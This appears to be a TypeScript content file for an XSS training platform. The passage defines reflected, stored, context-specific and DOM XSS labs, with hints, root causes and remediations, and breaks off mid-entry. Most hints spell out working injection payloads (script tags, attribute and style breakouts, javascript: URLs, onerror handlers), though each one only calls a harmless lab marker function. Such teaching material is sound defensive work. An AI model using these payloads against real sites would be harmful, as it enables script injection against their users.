export type Difficulty = "Beginner" | "Intermediate" | "Advanced" | "Expert" | "Pro";

export type Category =
  | "Reflected XSS"
  | "Stored XSS"
  | "XSS Contexts"
  | "DOM XSS"
  | "Filtering & Sanitization"
  | "Modern Framework XSS"
  | "CSP & Trusted Types"
  | "DOM Clobbering & Prototype Pollution"
  | "Black-Box / Real-World";

export const CATEGORY_ORDER: Category[] = [
  "Reflected XSS",
  "Stored XSS",
  "XSS Contexts",
  "DOM XSS",
  "Filtering & Sanitization",
  "Modern Framework XSS",
  "CSP & Trusted Types",
  "DOM Clobbering & Prototype Pollution",
  "Black-Box / Real-World",
];

export const XP_BY_DIFFICULTY: Record<Difficulty, number> = {
  Beginner: 10,
  Intermediate: 20,
  Advanced: 35,
  Expert: 50,
  Pro: 75,
};

export interface LabMeta {
  id: string;
  title: string;
  category: Category;
  difficulty: Difficulty;
  xssType: string;
  /** true once the lab has a real working vulnerable app + detection wired up */
  built: boolean;
}

export interface LabContent extends LabMeta {
  description: string;
  objective: string;
  hints: [string, string, string];
  rootCause: string;
  remediation: string;
  /** path to the raw-HTML vulnerable target app, served outside React */
  targetPath: string;
}

// ---------------------------------------------------------------------------
// Phase 1a — Reflected XSS (built)
// ---------------------------------------------------------------------------

const REFLECTED: LabContent[] = [
  {
    id: "R1",
    title: "Query Parameter Reflection",
    category: "Reflected XSS",
    difficulty: "Beginner",
    xssType: "Reflected — HTML body context",
    built: true,
    description:
      "A site search page echoes your search term back onto the results page so you can see what you searched for. Find out what happens if your search term contains HTML.",
    objective:
      "Get the vulnerable page to execute your JavaScript. Confirm it by calling window.__labImpact('R1') from your injected code — the page exposes that function for you to reach.",
    hints: [
      "View the page source (not devtools-rendered DOM) after searching for something. Where exactly does your input land in the raw HTML?",
      "If your input lands directly in the HTML body with no encoding, a plain <script> tag should run.",
      "Try: <script>window.__labImpact('R1')</script> as your search term.",
    ],
    rootCause:
      "The server took the raw 'q' query parameter and concatenated it directly into the HTML response without any output encoding.",
    remediation:
      "HTML-encode all user-controlled data before inserting it into an HTML body context (encode &, <, >, \", ').",
    targetPath: "/vuln/r1",
  },
  {
    id: "R2",
    title: "Path Parameter Reflection",
    category: "Reflected XSS",
    difficulty: "Beginner",
    xssType: "Reflected — HTML body context (URL path)",
    built: true,
    description:
      "A documentation site shows a breadcrumb like Home / Docs / {page} based on the URL path segment, not a query string.",
    objective: "Trigger window.__labImpact('R2') via the page breadcrumb.",
    hints: [
      "The vulnerable value isn't in ?query=..., it's part of the URL path itself, e.g. /vuln/r2/docs/<here>.",
      "Same idea as query-string reflection, just a different source location for the tainted data.",
      "Try putting <script>window.__labImpact('R2')</script> directly in the path segment.",
    ],
    rootCause:
      "The path segment is decoded and inserted into the breadcrumb HTML without encoding — developers often trust path segments more than query strings, which is a mistake.",
    remediation:
      "Treat every request-derived value the same way regardless of where it comes from (query, path, header, body) — encode on output.",
    targetPath: "/vuln/r2",
  },
  {
    id: "R3",
    title: "POST Parameter Reflection",
    category: "Reflected XSS",
    difficulty: "Beginner",
    xssType: "Reflected — HTML body context (POST body)",
    built: true,
    description:
      "A feedback form submits via POST and shows a 'Thanks for your feedback: ...' confirmation echoing what you typed.",
    objective: "Submit feedback that triggers window.__labImpact('R3').",
    hints: [
      "This one won't work by editing the URL — the tainted value travels in the request body.",
      "Use the actual form on the page (or your own POST request) rather than query parameters.",
      "Feedback message: <script>window.__labImpact('R3')</script>",
    ],
    rootCause:
      "Reflected XSS isn't limited to GET/query parameters — any request-controlled input reflected into the response is exploitable, including POST bodies.",
    remediation: "Encode all reflected output regardless of HTTP method.",
    targetPath: "/vuln/r3",
  },
  {
    id: "R4",
    title: "HTML Attribute Reflection",
    category: "Reflected XSS",
    difficulty: "Intermediate",
    xssType: "Reflected — quoted HTML attribute context",
    built: true,
    description:
      "A 'saved search' box pre-fills an <input value=\"...\"> with your last search term. A plain <script> tag here won't fire the way you expect — you're inside an attribute, not the HTML body.",
    objective: "Break out of the attribute to trigger window.__labImpact('R4').",
    hints: [
      "Your input lands inside value=\"...\" — a raw <script> tag typed as text will just show up as literal text inside the attribute, it won't parse as a tag.",
      "You need to close the attribute and the tag first, then open a new element.",
      "Try: \"><script>window.__labImpact('R4')</script>",
    ],
    rootCause:
      "The application encodes the value enough to avoid breaking the page visually, but does not encode the double-quote character, so a value containing \" can close the attribute early.",
    remediation:
      "HTML-attribute-encode the quote character (and always wrap attributes in quotes) so user input can never terminate the attribute.",
    targetPath: "/vuln/r4",
  },
  {
    id: "R5",
    title: "Error Page Reflection",
    category: "Reflected XSS",
    difficulty: "Intermediate",
    xssType: "Reflected — HTML body context (error handler)",
    built: true,
    description:
      "Requesting a page that doesn't exist shows a friendly 'Page /{path} was not found' message. Error handlers are frequently overlooked during security review.",
    objective:
      "Get the 404 handler to execute your script and call window.__labImpact('R5').",
    hints: [
      "Request an obviously-nonexistent path under /vuln/r5/ and see how it's echoed in the error message.",
      "Same reflected-XSS mechanics as R1-R3 — the difference is just which code path renders it.",
      "Path: /vuln/r5/<script>window.__labImpact('R5')</script>",
    ],
    rootCause:
      "Error/exception handling code paths are often written separately from the main application and skip the same output-encoding review the 'happy path' gets.",
    remediation:
      "Route error messages through the same auto-escaping templates as normal output — never hand-roll error HTML.",
    targetPath: "/vuln/r5",
  },
  {
    id: "R6",
    title: "Redirect Parameter Reflection",
    category: "Reflected XSS",
    difficulty: "Intermediate",
    xssType: "Reflected — HTML attribute / URL context",
    built: true,
    description:
      "After login, the app shows 'Continue to: <a href=\"...\">{next}</a>' using a ?next= parameter, rather than issuing a real redirect.",
    objective: "Use the next parameter to trigger window.__labImpact('R6').",
    hints: [
      "This value ends up inside an href attribute — think about what schemes a browser will execute when a link is clicked, not just what HTML you can inject.",
      "You don't strictly need to break out of the attribute here — what URL scheme executes JavaScript when clicked?",
      "Try ?next=javascript:window.__labImpact('R6') and click the resulting link on the page.",
    ],
    rootCause:
      "The application trusts the destination URL enough to place it directly in an href without validating the scheme, allowing javascript: URLs.",
    remediation:
      "Validate that redirect/link destinations use an allowed scheme (http/https) and ideally match an allow-list of destinations, not just HTML-encode the value.",
    targetPath: "/vuln/r6",
  },
  {
    id: "R7",
    title: "HTTP Header Reflection (User-Agent)",
    category: "Reflected XSS",
    difficulty: "Intermediate",
    xssType: "Reflected — HTML body context (request header)",
    built: true,
    description:
      "An internal 'request debug' page displays your browser's User-Agent header back to you, e.g. for troubleshooting.",
    objective:
      "Send a request with a crafted User-Agent header that triggers window.__labImpact('R7').",
    hints: [
      "The query string and body are irrelevant here — the tainted source is a request header.",
      "You'll need to send a custom HTTP request (browser devtools, curl, or an HTTP client) rather than just editing the URL, since browsers don't let you set User-Agent via a normal link.",
      "curl -A '<script>window.__labImpact(\"R7\")</script>' http://localhost:3000/vuln/r7 — then open the page normally in a browser isn't enough, since __labImpact must run in a real browser context. Use a browser extension or devtools request override to set User-Agent and load /vuln/r7 in the actual browser tab.",
    ],
    rootCause:
      "Any attacker-controlled request header reflected into a response is just as exploitable as a query parameter — headers are not inherently 'trusted' data.",
    remediation:
      "Encode header values the same way as any other user input before reflecting them into HTML.",
    targetPath: "/vuln/r7",
  },
  {
    id: "R8",
    title: "Multi-Parameter Reflection (Mixed Encoding)",
    category: "Reflected XSS",
    difficulty: "Intermediate",
    xssType: "Reflected — inconsistent encoding across parameters",
    built: true,
    description:
      "A product filter page reflects two parameters into the page: category (which is encoded properly) and sort (which the developer assumed was 'safe' because it's only ever a dropdown value — so it was never encoded).",
    objective:
      "Identify which of the two parameters is actually exploitable and trigger window.__labImpact('R8').",
    hints: [
      "Test both parameters independently — one behaves safely no matter what you send, the other doesn't.",
      "Just because a value normally comes from a <select> dropdown in the UI doesn't mean the server enforces that.",
      "Try tampering with ?sort=<script>window.__labImpact('R8')</script>&category=shoes directly in the URL.",
    ],
    rootCause:
      "Developers sometimes skip output encoding for values they assume are constrained by the UI (like a dropdown), forgetting that attackers can send arbitrary values directly to the server.",
    remediation:
      "Never assume a parameter is safe because of client-side UI constraints — encode all output consistently regardless of the expected input shape.",
    targetPath: "/vuln/r8",
  },
];

// ---------------------------------------------------------------------------
// Phase 1b — Stored XSS (built)
// ---------------------------------------------------------------------------

const STORED: LabContent[] = [
  {
    id: "S1",
    title: "Basic Comment XSS",
    category: "Stored XSS",
    difficulty: "Beginner",
    xssType: "Stored — HTML body context",
    built: true,
    description:
      "A blog post has a comment section. Comments are saved to the server and shown to every visitor who loads the page afterward — not just reflected back to you once.",
    objective:
      "Post a comment that executes for anyone who loads the page, triggering window.__labImpact('S1').",
    hints: [
      "This isn't reflected — submitting your comment won't show you anything special immediately. Reload the page afterward and see what renders.",
      "Whatever HTML your comment contains gets stored as-is and re-rendered on every page load, for every viewer, until the lab is reset.",
      "Post the comment: <script>window.__labImpact('S1')</script>",
    ],
    rootCause:
      "Comment text is stored exactly as submitted and rendered into the page with no output encoding at render time.",
    remediation:
      "Encode stored content at render time (not just at storage time) — every place stored data is displayed needs its own output encoding.",
    targetPath: "/vuln/s1",
  },
  {
    id: "S2",
    title: "Profile Bio XSS",
    category: "Stored XSS",
    difficulty: "Beginner",
    xssType: "Stored — HTML body context (profile page)",
    built: true,
    description:
      "Users can set a short bio on their profile page. The bio is saved and shown every time the profile is viewed.",
    objective:
      "Set a bio that triggers window.__labImpact('S2') whenever the profile page loads.",
    hints: [
      "Update your bio, then reload the profile page (not the edit form) to see how it renders.",
      "The bio field is stored and echoed back with no encoding at all.",
      "Set your bio to: <script>window.__labImpact('S2')</script>",
    ],
    rootCause:
      "The profile bio is saved verbatim and inserted into the page without HTML encoding whenever the profile is rendered.",
    remediation:
      "Encode all user-supplied profile fields at render time, regardless of how trustworthy the field seems.",
    targetPath: "/vuln/s2",
  },
  {
    id: "S3",
    title: "Username Display XSS",
    category: "Stored XSS",
    difficulty: "Beginner",
    xssType: "Stored — HTML body context (site-wide, multiple render points)",
    built: true,
    description:
      "Your display name shows up in more than one place: the top navigation bar and a 'recent activity' panel. Both pull from the same stored value.",
    objective:
      "Set a display name that triggers window.__labImpact('S3') — notice it fires from more than one location on the page.",
    hints: [
      "Change your display name, then reload — look at everywhere on the page your name appears.",
      "One stored value, rendered unescaped in two different places, means two independent chances to trigger the same stored payload.",
      "Set your display name to: <script>window.__labImpact('S3')</script>",
    ],
    rootCause:
      "The same unescaped stored value is rendered at multiple points in the page template — a single stored payload can execute more than once, and would affect anyone viewing any page that includes the nav bar.",
    remediation:
      "Centralize output encoding in a shared rendering helper so every render point is covered consistently, rather than relying on each template author to remember to encode it.",
    targetPath: "/vuln/s3",
  },
  {
    id: "S4",
    title: "Forum Reply XSS",
    category: "Stored XSS",
    difficulty: "Intermediate",
    xssType: "Stored — HTML body context (multi-user thread)",
    built: true,
    description:
      "A forum thread has an original post and a list of replies. Anyone who opens the thread afterward — a completely different visitor — sees every reply rendered, including yours.",
    objective:
      "Post a reply that triggers window.__labImpact('S4') for whoever opens the thread.",
    hints: [
      "The original post is safely encoded — it's specifically the replies that aren't.",
      "This is the same mechanic as S1, but frames the impact correctly: in a real forum, the next visitor to open this thread is a different person than you.",
      "Post the reply: <script>window.__labImpact('S4')</script>",
    ],
    rootCause:
      "Reply content is stored and rendered without encoding, so every future viewer of the thread executes whatever was posted — this is what makes stored XSS more dangerous than reflected XSS: no per-victim link needs to be sent.",
    remediation:
      "Encode all reply content at render time, and consider a content-security review process for any feature where one user's input is shown to other users.",
    targetPath: "/vuln/s4",
  },
  {
    id: "S5",
    title: "Support Ticket XSS — Admin View",
    category: "Stored XSS",
    difficulty: "Intermediate",
    xssType: "Stored — HTML body context (privileged-viewer only)",
    built: true,
    description:
      "Customers submit support tickets through a public form. Nothing renders back to the customer immediately — tickets are only ever displayed on the internal admin dashboard, which this lab simulates as a separate view.",
    objective:
      "Submit a ticket that triggers window.__labImpact('S5') when the (simulated) admin dashboard loads it — you'll need to open that view yourself to confirm.",
    hints: [
      "Submitting the ticket form shows you a plain confirmation — nothing suspicious there on purpose. The vulnerable render happens somewhere you haven't looked yet.",
      "Look for a link to the internal/admin view of this ticket system.",
      "Submit a ticket with the message: <script>window.__labImpact('S5')</script>, then open the admin dashboard view.",
    ],
    rootCause:
      "Ticket messages are stored and later rendered, unescaped, on an internal dashboard that customers can't see — but the vulnerability is identical to any other stored XSS. Impact often depends on who ends up viewing stored data, not just where it was submitted.",
    remediation:
      "Encode output on internal/admin tooling exactly as rigorously as public-facing pages — internal tools are a common blind spot precisely because they feel 'trusted'.",
    targetPath: "/vuln/s5",
  },
  {
    id: "S6",
    title: "Product Review XSS",
    category: "Stored XSS",
    difficulty: "Intermediate",
    xssType: "Stored — HTML body context (public listing page)",
    built: true,
    description:
      "An e-commerce product page shows customer reviews underneath the product description. Every visitor to the product page sees every review.",
    objective: "Post a review that triggers window.__labImpact('S6').",
    hints: [
      "The star rating and reviewer name are handled safely — focus on the review text itself.",
      "Same mechanic as the earlier stored labs — the interesting part here is the blast radius: this page gets far more traffic than a single forum thread.",
      "Post a review with the text: <script>window.__labImpact('S6')</script>",
    ],
    rootCause:
      "Review text is stored and rendered without output encoding on a high-traffic public page.",
    remediation:
      "Encode all user-generated content shown to other visitors, and prioritize security review for pages with the highest traffic and broadest audience.",
    targetPath: "/vuln/s6",
  },
  {
    id: "S7",
    title: "Uploaded File Name XSS",
    category: "Stored XSS",
    difficulty: "Intermediate",
    xssType: "Stored — HTML body context (metadata, not file content)",
    built: true,
    description:
      "A simple file manager lets you 'upload' a file (just its name, for this lab) and lists everything that's been uploaded. The vulnerability isn't in file content at all — it's in how the file's name is displayed.",
    objective:
      "Upload a file whose name triggers window.__labImpact('S7') when the file list renders.",
    hints: [
      "You don't need to upload any particular file content — the file name itself is the injection point.",
      "The file list renders each file's name directly into the page with no encoding.",
      "Upload a file named: <script>window.__labImpact('S7')</script>",
    ],
    rootCause:
      "File metadata (like a filename) is often treated as 'just a label' and skipped during output-encoding review, even though it's fully attacker-controlled.",
    remediation:
      "Treat every piece of user-controlled metadata — filenames, MIME types, custom headers — as untrusted output requiring encoding, not just the 'main' content fields.",
    targetPath: "/vuln/s7",
  },
  {
    id: "S8",
    title: "Private Message XSS",
    category: "Stored XSS",
    difficulty: "Intermediate",
    xssType: "Stored — HTML body context (delayed, recipient-only execution)",
    built: true,
    description:
      "A messaging feature lets you compose a private message to another user. It doesn't execute anything when you send it — only when the recipient opens their inbox, which this lab simulates as a separate view.",
    objective:
      "Send a message that triggers window.__labImpact('S8') only once the recipient's inbox view is opened.",
    hints: [
      "Sending the message should feel like nothing happened — that's expected. This payload is inert until a specific other view renders it.",
      "Find the recipient's inbox view and open it after sending your message.",
      "Send the message: <script>window.__labImpact('S8')</script>, then open the recipient inbox view.",
    ],
    rootCause:
      "Message content is stored and rendered unescaped, but only in the recipient's inbox view — a reminder that stored XSS impact can be delayed and scoped to a specific victim, not just 'anyone who visits the page'.",
    remediation:
      "Encode message content wherever it's rendered, for every recipient, regardless of how private or low-traffic that view seems.",
    targetPath: "/vuln/s8",
  },
];

// ---------------------------------------------------------------------------
// Phase 2 — XSS Contexts (built)
// ---------------------------------------------------------------------------

const CONTEXTS: LabContent[] = [
  {
    id: "C1",
    title: "HTML Body Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — HTML body (baseline)",
    built: true,
    description:
      "A simple notes app shows whatever text you type directly on the page. This is the baseline context: your input becomes part of the page's regular HTML content, with nothing else around it to escape from.",
    objective: "Get your note to trigger window.__labImpact('C1').",
    hints: [
      "Nothing is encoded here at all — this is the simplest possible context.",
      "Whatever you type is inserted directly as HTML, not as text.",
      "Note: <script>window.__labImpact('C1')</script>",
    ],
    rootCause:
      "User input is inserted directly into the page body with no output encoding whatsoever.",
    remediation:
      "HTML-encode any user-controlled value before inserting it into the body of a page.",
    targetPath: "/vuln/c1",
  },
  {
    id: "C2",
    title: "Quoted HTML Attribute Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — quoted HTML attribute",
    built: true,
    description:
      "An icon picker lets you set a custom tooltip label, rendered as a title=\"...\" attribute on a button. Your input lands inside a quoted attribute, not the page body — a plain <script> tag typed here won't parse as a tag.",
    objective: "Break out of the attribute to trigger window.__labImpact('C2').",
    hints: [
      "You're inside title=\"...\" — first figure out how to end that attribute and the tag it belongs to.",
      "A double-quote character ends the attribute value early; whatever comes after is parsed as regular HTML again.",
      "Label: \"><script>window.__labImpact('C2')</script>",
    ],
    rootCause:
      "The tooltip label is inserted into a quoted HTML attribute with no encoding, so a double-quote in the input terminates the attribute early.",
    remediation:
      "HTML-attribute-encode values inserted into quoted attributes, at minimum escaping the quote character used to wrap the attribute.",
    targetPath: "/vuln/c2",
  },
  {
    id: "C3",
    title: "Unquoted HTML Attribute Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — unquoted HTML attribute",
    built: true,
    description:
      "A theme customizer lets you set a CSS class name, inserted into class=YOUR_VALUE with no surrounding quotes at all — a common shortcut when developers assume the value will always be a single 'safe' word.",
    objective: "Trigger window.__labImpact('C3') using the unquoted attribute.",
    hints: [
      "There's no quote character to escape here at all — the attribute simply isn't wrapped in quotes.",
      "In an unquoted attribute, a plain space ends the value and lets you start typing a brand new attribute right after it (a stray > would also end the tag entirely, if you'd rather try that route).",
      "Theme value: x onmouseover=window.__labImpact('C3') — then hover your mouse over the preview box to fire it.",
    ],
    rootCause:
      "The class name is inserted into the tag without surrounding quotes, so whitespace in the input is enough to break out and inject new attributes — no quote-breakout or tag-breakout technique is even needed.",
    remediation:
      "Always wrap HTML attribute values in quotes, and encode the value regardless — never rely on 'it's only ever one word' assumptions.",
    targetPath: "/vuln/c3",
  },
  {
    id: "C4",
    title: "Event Handler Attribute Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — inline event handler (nested JS-in-HTML)",
    built: true,
    description:
      "An interactive greeting card lets you set your name, which is passed into an inline onclick handler: onclick=\"greet('YOUR_NAME')\". This is HTML-attribute context and JavaScript-string context at the same time.",
    objective: "Trigger window.__labImpact('C4') via the onclick handler.",
    hints: [
      "You're inside both an HTML attribute AND a JavaScript string literal at once — think about which layer to break out of first.",
      "Closing the JavaScript string with a matching quote lets you write a new, independent JavaScript statement before the handler ends.",
      "Name: ');window.__labImpact('C4');//",
    ],
    rootCause:
      "User input is concatenated directly into an inline event handler's JavaScript string with no JavaScript-string escaping, letting an attacker-supplied quote terminate the string and inject new statements.",
    remediation:
      "Avoid inline event handlers entirely — attach event listeners in JavaScript instead of building onclick=\"...\" strings from user data.",
    targetPath: "/vuln/c4",
  },
  {
    id: "C5",
    title: "JavaScript String Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — inline <script> string literal",
    built: true,
    description:
      "A page embeds your username into an inline script as a JavaScript variable: var currentUser = \"YOUR_NAME\";. You're inside a <script> block already — no HTML tag needed to execute code here.",
    objective: "Trigger window.__labImpact('C5') from inside the script variable.",
    hints: [
      "You don't need <script> tags here at all — you're already inside one.",
      "End the JavaScript string with a matching quote, add a semicolon, then write a fresh statement.",
      "Username: \";window.__labImpact('C5');//",
    ],
    rootCause:
      "User input is concatenated directly into a JavaScript string literal inside an inline <script> block with no JavaScript-string escaping.",
    remediation:
      "Never build inline <script> content via string concatenation of user data — pass data to scripts via safely-serialized JSON in a non-executable element (e.g. a script type=\"application/json\" tag) instead.",
    targetPath: "/vuln/c5",
  },
  {
    id: "C6",
    title: "URL Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — href/URL attribute",
    built: true,
    description:
      "A 'Share this page' button's destination is built from a returnTo parameter and placed into an href attribute. The value is HTML-encoded correctly — but that alone doesn't make a URL context safe.",
    objective: "Trigger window.__labImpact('C6') via the share link.",
    hints: [
      "You can't break out of the attribute here — quotes and angle brackets are properly encoded.",
      "The issue isn't the encoding, it's that any URL scheme is accepted, including one that runs code directly.",
      "returnTo value: javascript:window.__labImpact('C6') — then click the resulting link.",
    ],
    rootCause:
      "HTML-encoding a value is not the same as validating it as a safe URL — encoding prevents breaking out of the attribute, but does nothing to stop a javascript: scheme from being accepted as the href value.",
    remediation:
      "Validate that URLs used in href/src attributes use an allowed scheme (http/https, or a relative path) in addition to HTML-encoding them.",
    targetPath: "/vuln/c6",
  },
  {
    id: "C7",
    title: "CSS Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — <style> block (breakout, not CSS execution)",
    built: true,
    description:
      "A theme picker lets you set an accent color, inserted directly into a <style> block. Modern browsers don't execute JavaScript from CSS property values anymore — but that doesn't mean this context is safe.",
    objective: "Trigger window.__labImpact('C7') from the accent color field.",
    hints: [
      "Trying to get JavaScript to run *as CSS* is a dead end in a modern browser — think about this differently.",
      "You're inside a <style> tag. What HTML sequence would end that tag entirely, putting you back in regular HTML parsing?",
      "Accent color: red;}</style><script>window.__labImpact('C7')</script><style>",
    ],
    rootCause:
      "The accent color value is inserted into a <style> block with no encoding, and nothing prevents the literal sequence </style> from appearing in it — which closes the style element early and lets subsequent content, including a <script> tag, be parsed as normal HTML.",
    remediation:
      "Strictly validate CSS values against an expected format (e.g. a hex color pattern) rather than accepting arbitrary text, and encode/escape any characters that could close the surrounding <style> tag.",
    targetPath: "/vuln/c7",
  },
  {
    id: "C8",
    title: "JSON-in-HTML Context",
    category: "XSS Contexts",
    difficulty: "Intermediate",
    xssType: "Context — JSON embedded inside a <script> block",
    built: true,
    description:
      "A product page embeds product data as JSON directly inside a <script> tag for client-side JavaScript to read: var product = {\"name\": \"YOUR_INPUT\"};. The value is built with simple string concatenation, not a real JSON encoder.",
    objective: "Trigger window.__labImpact('C8') via the embedded product name.",
    hints: [
      "This looks like a JavaScript string context (like C5) — but check whether normal JSON-string escaping (like \\\") is enough on its own to fully solve it, or whether the surrounding <script> tag is the real target.",
      "The browser's HTML parser looks for the literal characters </script> to end a script block — it doesn't understand or care about JSON syntax inside it.",
      "Product name: </script><script>window.__labImpact('C8')</script>",
    ],
    rootCause:
      "Data is embedded inside a <script> block via raw string concatenation instead of a proper JSON encoder, and even proper JSON encoding alone wouldn't stop a literal </script> sequence from closing the block early — that also needs escaping.",
    remediation:
      "Use a real JSON serializer for embedded data, and additionally escape the '<' character in JSON embedded inside HTML (e.g. encode '</' as '<\\/') so it can never close the surrounding <script> tag.",
    targetPath: "/vuln/c8",
  },
];

// ---------------------------------------------------------------------------
// Phase 3 — DOM XSS (built)
// ---------------------------------------------------------------------------

const DOM: LabContent[] = [
  {
    id: "D1",
    title: "Hash → innerHTML",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — location.hash source, innerHTML sink",
    built: true,
    description:
      "A greeting widget reads the URL fragment (everything after #) with client-side JavaScript and inserts it into the page via innerHTML. The fragment is never sent to the server at all — this executes entirely in your browser.",
    objective: "Set a URL fragment that triggers window.__labImpact('D1').",
    hints: [
      "Check the page's source and scripts — look for something reading location.hash.",
      "Because the fragment never reaches the server, the request/response log for this lab will look completely unremarkable no matter what you put after the #.",
      "Try this URL fragment: #<img src=x onerror=window.__labImpact('D1')>",
    ],
    rootCause:
      "Client-side JavaScript reads location.hash and assigns it to innerHTML with no encoding — a purely client-side source-to-sink flow with no server involvement.",
    remediation:
      "Treat location.hash (and any other client-side source) as untrusted input. Use textContent for plain text, or a sanitizer if HTML is genuinely required.",
    targetPath: "/vuln/d1",
  },
  {
    id: "D2",
    title: "Query String → document.write",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — location.search source, document.write sink",
    built: true,
    description:
      "A page personalizes itself with a ?name= parameter, read by client-side JavaScript and written into the page using document.write during initial page load.",
    objective: "Trigger window.__labImpact('D2') via the name parameter.",
    hints: [
      "The server always returns the exact same static HTML — check the request log and notice nothing about it varies with your input; the interesting part happens after the page loads, in the browser.",
      "document.write inserts raw HTML exactly like innerHTML would — same rules apply.",
      "Try: /vuln/d2?name=<img src=x onerror=window.__labImpact('D2')>",
    ],
    rootCause:
      "Client-side JavaScript reads location.search and passes it to document.write with no encoding.",
    remediation:
      "Avoid document.write entirely in modern code; if you must build HTML dynamically, encode any untrusted values first.",
    targetPath: "/vuln/d2",
  },
  {
    id: "D3",
    title: "SPA Client-Side State → innerHTML",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — in-memory client state source, innerHTML sink",
    built: true,
    description:
      "A single-page app lets you create custom tabs without ever reloading the page. Tab names are held entirely in client-side JavaScript state and rendered into the tab bar via innerHTML when you switch to one.",
    objective:
      "Create a custom tab whose name triggers window.__labImpact('D3') when you switch to it.",
    hints: [
      "There's no server request involved in creating or switching tabs at all — this all happens in memory, in the browser.",
      "Whatever you type as the tab name gets inserted directly into the tab bar's HTML.",
      "Tab name: <img src=x onerror=window.__labImpact('D3')>",
    ],
    rootCause:
      "Client-side application state (not a URL, not storage — just an in-memory JavaScript array) is rendered into the DOM via innerHTML with no encoding. DOM XSS doesn't require a URL-based source at all.",
    remediation:
      "Encode any user-supplied value at render time regardless of where it's stored between input and render — including plain in-memory JavaScript state.",
    targetPath: "/vuln/d3",
  },
  {
    id: "D4",
    title: "localStorage → Unsafe Render",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — localStorage source, innerHTML sink",
    built: true,
    description:
      "A 'welcome back' banner reads a saved display name from localStorage and renders it via innerHTML every time the page loads.",
    objective:
      "Save a display name that triggers window.__labImpact('D4') the next time the page loads.",
    hints: [
      "Set your display name using the form provided, then reload the page (not just re-submit the form) to see how the banner renders it.",
      "localStorage persists across reloads and even browser restarts — this is exactly why it needs to be treated as untrusted on every read, not just trusted because 'we wrote it ourselves earlier'.",
      "Display name: <img src=x onerror=window.__labImpact('D4')>",
    ],
    rootCause:
      "A value read from localStorage is inserted into the page via innerHTML with no encoding. Anything that can end up in localStorage — including from an entirely different vulnerable feature, or direct devtools tampering — becomes an execution path here.",
    remediation:
      "Encode any value read from Web Storage before rendering it, exactly as you would for a value from the network.",
    targetPath: "/vuln/d4",
  },
  {
    id: "D5",
    title: "sessionStorage → Unsafe Render",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — sessionStorage source, innerHTML sink",
    built: true,
    description:
      "A message composer auto-saves your draft to sessionStorage as you type, and a 'Preview draft' button renders the saved draft via innerHTML.",
    objective:
      "Type a draft that triggers window.__labImpact('D5') when previewed.",
    hints: [
      "Typing auto-saves as you go — check what actually happens when you click 'Preview draft' afterward.",
      "sessionStorage only lasts for the current tab, but it's exploited exactly the same way as localStorage.",
      "Draft text: <img src=x onerror=window.__labImpact('D5')>",
    ],
    rootCause:
      "A value read from sessionStorage is rendered via innerHTML with no output encoding.",
    remediation:
      "Encode any value read from sessionStorage before rendering it, the same as any other untrusted source.",
    targetPath: "/vuln/d5",
  },
  {
    id: "D6",
    title: "Referrer-Based DOM XSS",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — document.referrer source, innerHTML sink",
    built: true,
    description:
      "A page shows 'You arrived here from: {referrer}' using document.referrer, read and rendered entirely with client-side JavaScript.",
    objective:
      "Arrive at the destination page with a crafted referrer that triggers window.__labImpact('D6').",
    hints: [
      "document.referrer is set by the browser to the full URL of whichever page you clicked a link from — including its query string.",
      "You'll need to visit a 'from' page whose own URL contains your payload, then click the link on that page to navigate to the destination.",
      "Visit /vuln/d6/from?x=<img src=x onerror=window.__labImpact('D6')> and click the link on that page.",
    ],
    rootCause:
      "document.referrer is fully attacker-influenceable (an attacker controls the URL of the page they link from) and is rendered via innerHTML with no encoding.",
    remediation:
      "Treat document.referrer as untrusted input and encode it before rendering, same as any URL-derived value.",
    targetPath: "/vuln/d6/from",
  },
  {
    id: "D7",
    title: "Dynamic Template Rendering",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — live client-side template, innerHTML sink",
    built: true,
    description:
      "A signature editor shows a live preview as you type, built entirely client-side with a JavaScript template string inserted via innerHTML — no server round trip for every keystroke.",
    objective: "Type a signature that triggers window.__labImpact('D7') in the live preview.",
    hints: [
      "The preview updates immediately as you type — that's your signal this is happening client-side, not server-side.",
      "The template wraps your input in some formatting HTML but doesn't encode it first.",
      "Signature: <img src=x onerror=window.__labImpact('D7')>",
    ],
    rootCause:
      "A client-side template literal concatenates user input directly into an HTML string that's then assigned to innerHTML, with no encoding step.",
    remediation:
      "Encode values before interpolating them into any HTML template, whether it's rendered on the server or the client.",
    targetPath: "/vuln/d7",
  },
  {
    id: "D8",
    title: "Unsafe URL Handling (Navigation Sink)",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — script-driven navigation sink (location assignment)",
    built: true,
    description:
      "A 'Quick Jump' feature reads a ?dest= parameter with JavaScript and assigns it directly to window.location.href to navigate you there — no scheme validation.",
    objective: "Trigger window.__labImpact('D8') via the quick-jump destination.",
    hints: [
      "This is a different kind of sink than an href attribute — the assignment happens via a JavaScript navigation API, not HTML markup.",
      "Assigning a javascript: URL to location.href executes it in the current page, the same as clicking a javascript: link would.",
      "Try: /vuln/d8?dest=javascript:window.__labImpact('D8')",
    ],
    rootCause:
      "User input is passed directly to a navigation sink (location.href assignment) with no validation of the URL scheme.",
    remediation:
      "Validate that any user-controlled navigation target uses an allowed scheme before assigning it to location — the same rule as for href attributes applies to script-driven navigation.",
    targetPath: "/vuln/d8",
  },
  {
    id: "D9",
    title: "DOM Search Results Rendering",
    category: "DOM XSS",
    difficulty: "Advanced",
    xssType: "DOM — multi-step client-side transform before sink",
    built: true,
    description:
      "A client-side search box highlights your search term inside a block of sample text by wrapping matches in <mark> tags, then renders the result via innerHTML. There's a processing step in between the source and the sink — but it doesn't sanitize anything.",
    objective: "Trigger window.__labImpact('D9') via the search box.",
    hints: [
